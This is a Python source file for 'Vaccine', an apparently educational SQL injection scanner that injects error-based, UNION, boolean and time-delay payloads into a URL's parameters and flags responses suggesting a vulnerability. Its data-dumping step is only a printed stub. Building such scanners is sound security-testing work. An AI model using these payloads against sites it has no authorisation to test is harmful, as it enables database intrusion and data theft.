#!/usr/bin/env python3
"""
Vaccine - SQL Injection Detection Tool
A simple SQL injection scanner that detects vulnerabilities in web applications.
"""

import argparse
import requests
import json
import time
import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from datetime import datetime

class VaccineScanner:
    def __init__(self, url, method='GET', output_file='vaccine_results.json'):
        self.url = url
        self.method = method.upper()
        self.output_file = output_file
        self.results = {
            'url': url,
            'method': method,
            'timestamp': datetime.now().isoformat(),
            'vulnerable': False,
            'vulnerabilities': []
        }
        
        # SQL Injection payloads for different methods and databases
        self.payloads = {
            'error_based': [
                "'",
                "\"",
                "' OR '1'='1",
                "' OR '1'='1' --",
                "' OR '1'='1' /*",
                "1' AND 1=1 --",
                "1' AND 1=2 --",
            ],
            'union_based': [
                "' UNION SELECT NULL--",
                "' UNION SELECT NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL--",
                "' UNION ALL SELECT NULL--",
                "' UNION ALL SELECT NULL,NULL--",
                "1' ORDER BY 1--",
                "1' ORDER BY 2--",
                "1' ORDER BY 3--",
            ],
            'boolean_based': [
                "1' AND '1'='1",
                "1' AND '1'='2",
                "1 AND 1=1",
                "1 AND 1=2",
            ],
            'time_based': [
                "1' AND SLEEP(5)--",  # MySQL
                "1' WAITFOR DELAY '0:0:5'--",  # MSSQL
                "1' AND pg_sleep(5)--",  # PostgreSQL
            ]
        }
        
        # Database error signatures
        self.db_errors = {
            'MySQL': [
                'you have an error in your sql syntax',
                'warning: mysql',
                'mysqlclient',
                'com.mysql.jdbc',
                'mysql_fetch',
            ],
            'PostgreSQL': [
                'postgresql',
                'warning: pg_',
                'pgsql',
                'pg_query',
            ],
            'MSSQL': [
                'microsoft sql server',
                'odbc sql server',
                'sqlserver',
                'mssql',
            ],
            'Oracle': [
                'ora-[0-9][0-9][0-9][0-9]',
                'oracle error',
                'oracle.jdbc',
            ],
            'SQLite': [
                'sqlite_',
                'sqlite error',
                'sqlite3',
            ]
        }
    
    def parse_url(self):
        """Parse URL and extract parameters"""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        return parsed, params
    
    def make_request(self, url, params=None, data=None):
        """Make HTTP request with error handling"""
        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
            
            if self.method == 'GET':
                response = requests.get(url, params=params, headers=headers, timeout=10)
            elif self.method == 'POST':
                response = requests.post(url, data=data, headers=headers, timeout=10)
            else:
                response = requests.get(url, params=params, headers=headers, timeout=10)
            
            return response
        except Exception as e:
            print(f"[!] Error making request: {e}")
            return None
    
    def detect_database(self, response_text):
        """Detect database type from error messages"""
        detected = []
        response_lower = response_text.lower()
        
        for db_name, signatures in self.db_errors.items():
            for signature in signatures:
                if re.search(signature, response_lower):
                    detected.append(db_name)
                    break
        
        return list(set(detected))
    
    def test_error_based(self, parsed_url, params):
        """Test for error-based SQL injection"""
        print("\n[*] Testing Error-Based SQL Injection...")
        vulnerabilities = []
        
        for param_name in params.keys():
            print(f"[*] Testing parameter: {param_name}")
            
            for payload in self.payloads['error_based']:
                test_params = params.copy()
                test_params[param_name] = [payload]
                
                # Reconstruct URL
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse((
                    parsed_url.scheme,
                    parsed_url.netloc,
                    parsed_url.path,
                    parsed_url.params,
                    new_query,
                    parsed_url.fragment
                ))
                
                response = self.make_request(test_url)
                if not response:
                    continue
                
                # Check for SQL errors
                detected_dbs = self.detect_database(response.text)
                
                if detected_dbs:
                    vuln = {
                        'type': 'Error-Based',
                        'parameter': param_name,
                        'payload': payload,
                        'database': detected_dbs,
                        'evidence': 'SQL error detected in response'
                    }
                    vulnerabilities.append(vuln)
                    print(f"[+] VULNERABLE! Parameter: {param_name}, DB: {detected_dbs}, Payload: {payload}")
                    self.results['vulnerable'] = True
                    break
            
            if vulnerabilities:
                break
        
        return vulnerabilities
    
    def test_union_based(self, parsed_url, params):
        """Test for union-based SQL injection"""
        print("\n[*] Testing Union-Based SQL Injection...")
        vulnerabilities = []
        
        for param_name in params.keys():
            print(f"[*] Testing parameter: {param_name}")
            
            # Get baseline response
            baseline_response = self.make_request(self.url)
            if not baseline_response:
                continue
            
            baseline_length = len(baseline_response.text)
            
            for payload in self.payloads['union_based']:
                test_params = params.copy()
                test_params[param_name] = [payload]
                
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse((
                    parsed_url.scheme,
                    parsed_url.netloc,
                    parsed_url.path,
                    parsed_url.params,
                    new_query,
                    parsed_url.fragment
                ))
                
                response = self.make_request(test_url)
                if not response:
                    continue
                
                # Check for UNION success indicators
                response_length = len(response.text)
                length_diff = abs(response_length - baseline_length)
                
                # Check for SQL errors or significant changes
                detected_dbs = self.detect_database(response.text)
                
                if detected_dbs or length_diff > 100:
                    vuln = {
                        'type': 'Union-Based',
                        'parameter': param_name,
                        'payload': payload,
                        'database': detected_dbs if detected_dbs else ['Unknown'],
                        'evidence': f'Response length changed by {length_diff} bytes'
                    }
                    vulnerabilities.append(vuln)
                    print(f"[+] VULNERABLE! Parameter: {param_name}, Payload: {payload}")
                    self.results['vulnerable'] = True
                    break
            
            if vulnerabilities:
                break
        
        return vulnerabilities
    
    def test_boolean_based(self, parsed_url, params):
        """Test for boolean-based blind SQL injection"""
        print("\n[*] Testing Boolean-Based SQL Injection...")
        vulnerabilities = []
        
        for param_name in params.keys():
            print(f"[*] Testing parameter: {param_name}")
            
            # Test with true condition
            true_payload = "1' AND '1'='1"
            test_params_true = params.copy()
            test_params_true[param_name] = [true_payload]
            
            new_query_true = urlencode(test_params_true, doseq=True)
            test_url_true = urlunparse((
                parsed_url.scheme,
                parsed_url.netloc,
                parsed_url.path,
                parsed_url.params,
                new_query_true,
                parsed_url.fragment
            ))
            
            response_true = self.make_request(test_url_true)
            if not response_true:
                continue
            
            # Test with false condition
            false_payload = "1' AND '1'='2"
            test_params_false = params.copy()
            test_params_false[param_name] = [false_payload]
            
            new_query_false = urlencode(test_params_false, doseq=True)
            test_url_false = urlunparse((
                parsed_url.scheme,
                parsed_url.netloc,
                parsed_url.path,
                parsed_url.params,
                new_query_false,
                parsed_url.fragment
            ))
            
            response_false = self.make_request(test_url_false)
            if not response_false:
                continue
            
            # Compare responses
            if response_true.text != response_false.text:
                length_diff = abs(len(response_true.text) - len(response_false.text))
                if length_diff > 10:  # Significant difference
                    vuln = {
                        'type': 'Boolean-Based',
                        'parameter': param_name,
                        'payload': f'True: {true_payload}, False: {false_payload}',
                        'database': ['Unknown'],
                        'evidence': f'Responses differ by {length_diff} bytes'
                    }
                    vulnerabilities.append(vuln)
                    print(f"[+] VULNERABLE! Parameter: {param_name} (Boolean-based)")
                    self.results['vulnerable'] = True
                    break
        
        return vulnerabilities
    
    def test_time_based(self, parsed_url, params):
        """Test for time-based blind SQL injection"""
        print("\n[*] Testing Time-Based SQL Injection...")
        vulnerabilities = []
        
        for param_name in params.keys():
            print(f"[*] Testing parameter: {param_name}")
            
            # Get baseline timing
            start = time.time()
            baseline_response = self.make_request(self.url)
            baseline_time = time.time() - start
            
            if not baseline_response:
                continue
            
            for payload in self.payloads['time_based']:
                test_params = params.copy()
                test_params[param_name] = [payload]
                
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse((
                    parsed_url.scheme,
                    parsed_url.netloc,
                    parsed_url.path,
                    parsed_url.params,
                    new_query,
                    parsed_url.fragment
                ))
                
                start = time.time()
                response = self.make_request(test_url)
                elapsed = time.time() - start
                
                if not response:
                    continue
                
                # Check if response took significantly longer (indicating sleep/delay)
                if elapsed > baseline_time + 4:  # At least 4 seconds delay
                    db_type = 'MySQL' if 'SLEEP' in payload else 'MSSQL' if 'WAITFOR' in payload else 'PostgreSQL'
                    vuln = {
                        'type': 'Time-Based',
                        'parameter': param_name,
                        'payload': payload,
                        'database': [db_type],
                        'evidence': f'Response delayed by {elapsed - baseline_time:.2f} seconds'
                    }
                    vulnerabilities.append(vuln)
                    print(f"[+] VULNERABLE! Parameter: {param_name}, DB: {db_type}")
                    self.results['vulnerable'] = True
                    break
            
            if vulnerabilities:
                break
        
        return vulnerabilities
    
    def extract_database_info(self, vuln):
        """Extract database information from vulnerable endpoint"""
        print("\n[*] Attempting to extract database information...")
        
        db_info = {
            'databases': [],
            'tables': [],
            'columns': [],
            'data': []
        }
        
        # This is a simplified version - in a real tool, you'd use specific
        # payloads based on the detected database type
        print("[*] Database extraction requires specific payloads per DB type")
        print("[*] This would include:")
        print("    - Enumerating database names")
        print("    - Enumerating table names")
        print("    - Enumerating column names")
        print("    - Dumping data")
        
        return db_info
    
    def save_results(self):
        """Save scan results to file"""
        try:
            with open(self.output_file, 'w') as f:
                json.dump(self.results, f, indent=4)
            print(f"\n[*] Results saved to: {self.output_file}")
        except Exception as e:
            print(f"[!] Error saving results: {e}")
    
    def scan(self):
        """Main scanning function"""
        print("=" * 60)
        print("VACCINE - SQL Injection Scanner")
        print("=" * 60)
        print(f"[*] Target URL: {self.url}")
        print(f"[*] Method: {self.method}")
        print(f"[*] Output file: {self.output_file}")
        
        # Parse URL
        parsed_url, params = self.parse_url()
        
        if not params:
            print("[!] No parameters found in URL. Cannot test for SQL injection.")
            return
        
        print(f"[*] Found parameters: {', '.join(params.keys())}")
        
        # Run tests
        all_vulns = []
        
        # Test Error-Based (supports MySQL, PostgreSQL, MSSQL, Oracle, SQLite)
        error_vulns = self.test_error_based(parsed_url, params)
        all_vulns.extend(error_vulns)
        
        # Test Union-Based (works across multiple databases)
        union_vulns = self.test_union_based(parsed_url, params)
        all_vulns.extend(union_vulns)
        
        # Test Boolean-Based (database agnostic)
        boolean_vulns = self.test_boolean_based(parsed_url, params)
        all_vulns.extend(boolean_vulns)
        
        # Test Time-Based (supports MySQL, MSSQL, PostgreSQL)
        time_vulns = self.test_time_based(parsed_url, params)
        all_vulns.extend(time_vulns)
        
        # Store results
        self.results['vulnerabilities'] = all_vulns
        
        # Print summary
        print("\n" + "=" * 60)
        print("SCAN SUMMARY")
        print("=" * 60)
        
        if self.results['vulnerable']:
            print(f"[+] VULNERABLE! Found {len(all_vulns)} SQL injection(s)")
            for i, vuln in enumerate(all_vulns, 1):
                print(f"\n[{i}] Type: {vuln['type']}")
                print(f"    Parameter: {vuln['parameter']}")
                print(f"    Payload: {vuln['payload']}")
                print(f"    Database: {', '.join(vuln['database'])}")
                print(f"    Evidence: {vuln['evidence']}")
            
            # Attempt to extract database info if vulnerable
            if all_vulns:
                db_info = self.extract_database_info(all_vulns[0])
                self.results['database_info'] = db_info
        else:
            print("[*] No SQL injection vulnerabilities detected")
        
        print("=" * 60)
        
        # Save results
        self.save_results()


def main():
    parser = argparse.ArgumentParser(
        description='Vaccine - SQL Injection Detection Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  ./vaccine.py "http://example.com/page.php?id=1"
  ./vaccine.py -X POST "http://example.com/login.php"
  ./vaccine.py -o results.json "http://example.com/page.php?id=1&name=test"
        """
    )
    
    parser.add_argument('url', help='Target URL to scan')
    parser.add_argument('-o', '--output', default='vaccine_results.json',
                        help='Output file for results (default: vaccine_results.json)')
    parser.add_argument('-X', '--method', default='GET',
                        help='HTTP method to use (default: GET)')
    
    args = parser.parse_args()
    
    # Create scanner and run
    scanner = VaccineScanner(args.url, args.method, args.output)
    scanner.scan()


if __name__ == '__main__':
    main()
